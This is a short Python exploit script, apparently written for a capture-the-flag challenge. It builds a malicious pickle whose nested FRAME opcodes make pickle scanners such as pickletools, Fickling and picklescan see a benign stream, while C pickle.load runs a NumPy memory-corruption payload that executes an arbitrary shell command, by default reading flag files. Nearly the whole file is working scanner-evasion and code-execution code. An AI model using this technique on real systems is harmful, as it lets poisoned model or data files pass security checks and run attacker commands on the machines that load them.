#!/usr/bin/env python3
"""Wrap a pickle in nested FRAMEs to make pickletools/Fickling and C pickle.load
follow different byte streams when loading from a buffered file."""
import struct, subprocess, sys

# Build the NumPy-only (picklescan-allowlisted) memory-corruption payload.
cmd = sys.argv[1] if len(sys.argv) > 1 else "cat /srv/flag-*.txt 2>/dev/null"
delta = sys.argv[2] if len(sys.argv) > 2 else "0x126dce0"
mal = bytes.fromhex(
    subprocess.check_output([sys.executable, "numpy_exploit.py", delta, cmd], text=True).strip()
)

# Outer frame must exceed BufferedReader.peek() (normally 4096), so loading it
# forces a direct read and leaves the OS file offset at the end of the frame.
outer_len = 20_000
# The nested frame must exceed the unread outer-buffer remainder. Its payload is
# physically after the outer frame, where C _pickle will fetch it from.
inner_len = 22_000
assert inner_len > outer_len - 9 and inner_len >= len(mal) + 6

# Scanner/Fickling path inside the outer frame: STOP immediately, then one
# self-contained bytes pickle filling exactly to the outer boundary.
fill_n = outer_len - (9 + 2 + 6)
outer_payload = (
    b'\x95' + struct.pack('<Q', inner_len) + # nested FRAME
    b'N.' +                                  # first, safe pickle
    b'B' + struct.pack('<I', fill_n) + b'\0' * fill_n + b'.'
)
assert len(outer_payload) == outer_len

# pickletools scanners will also inspect bytes following the outer frame. They
# see the allowlisted NumPy payload, then a benign bytes pickle. C load stops at
# the malicious payload's STOP and ignores that padding.
tail_n = inner_len - len(mal) - 6
tail = mal + b'B' + struct.pack('<I', tail_n) + b'\0' * tail_n + b'.'
assert len(tail) == inner_len

payload = b'\x80\x04\x95' + struct.pack('<Q', outer_len) + outer_payload + tail
sys.stdout.write(payload.hex())
